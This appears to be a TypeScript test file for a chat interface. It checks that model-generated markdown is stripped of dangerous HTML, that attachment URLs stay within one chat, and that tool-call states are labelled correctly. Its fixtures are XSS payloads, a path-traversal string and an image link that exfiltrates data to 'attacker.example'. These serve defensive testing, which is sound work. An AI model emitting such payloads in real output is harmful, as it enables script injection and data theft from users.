import { renderToStaticMarkup } from 'react-dom/server';
import { describe, expect, it } from 'vitest';
import { MessageResponse } from '@/components/ai-elements/message';
import { isOwnAttachment } from './MessageList';
import { toolCallState } from './ToolCall';

const CHAT = 'c0ffee00-0000-4000-8000-000000000001';

describe('markdown from the model', () => {
  const render = (markdown: string): string => renderToStaticMarkup(<MessageResponse>{markdown}</MessageResponse>);

  it('renders ordinary markdown', () => {
    const html = render('# Title\n\nSome **bold** text and `code`.');
    expect(html).toContain('Title');
    expect(html).toContain('bold');
  });

  it('never emits script tags, event handlers or javascript: links', () => {
    const html = render(
      [
        '<script>alert("x")</script>',
        '<img src="x" onerror="alert(1)">',
        '<iframe src="https://example.com"></iframe>',
        '<a href="javascript:alert(1)">raw link</a>',
        '[markdown link](javascript:alert(2))',
        '<div onclick="alert(3)" style="position:fixed">overlay</div>',
        '![tracking pixel](https://attacker.example/pixel.png?leak=secret)',
        '<img src="https://attacker.example/raw.png">',
        '![inline](data:image/png;base64,AAAA)',
      ].join('\n\n'),
    );
    expect(html).not.toMatch(/<script/i);
    expect(html).not.toMatch(/<iframe/i);
    expect(html).not.toMatch(/onerror\s*=/i);
    expect(html).not.toMatch(/onclick\s*=/i);
    expect(html).not.toMatch(/href\s*=\s*"javascript:/i);
    expect(html).not.toMatch(/style\s*=/i);
    // No image is ever loaded from model output: it could carry data out in its URL.
    expect(html).not.toMatch(/<img/i);
    expect(html).not.toContain('attacker.example');
    // The harmless text around the dangerous markup is still shown.
    expect(html).toContain('overlay');
    expect(html).toContain('markdown link');
  });
});

describe('isOwnAttachment', () => {
  it('accepts only attachment URLs of the same chat', () => {
    expect(isOwnAttachment({ url: `/api/chats/${CHAT}/attachments/0f0f0f0f-0000-4000-8000-00000000000a` }, CHAT)).toBe(true);
    for (const url of [
      'https://example.com/a.png',
      'data:image/png;base64,AAAA',
      'javascript:alert(1)',
      `/api/chats/other/attachments/0f0f0f0f-0000-4000-8000-00000000000a`,
      `/api/chats/${CHAT}/attachments/../../../session`,
      `/api/chats/${CHAT}/attachments/`,
    ]) {
      expect(isOwnAttachment({ url }, CHAT)).toBe(false);
    }
  });
});

describe('toolCallState', () => {
  it('only calls a tool "running" while its turn is', () => {
    expect(toolCallState({ state: 'input-available' }, true)).toBe('running');
    expect(toolCallState({ state: 'input-available' }, false)).toBe('unfinished');
    expect(toolCallState({ state: 'output-available' }, false)).toBe('done');
    expect(toolCallState({ state: 'output-error' }, true)).toBe('failed');
  });
});
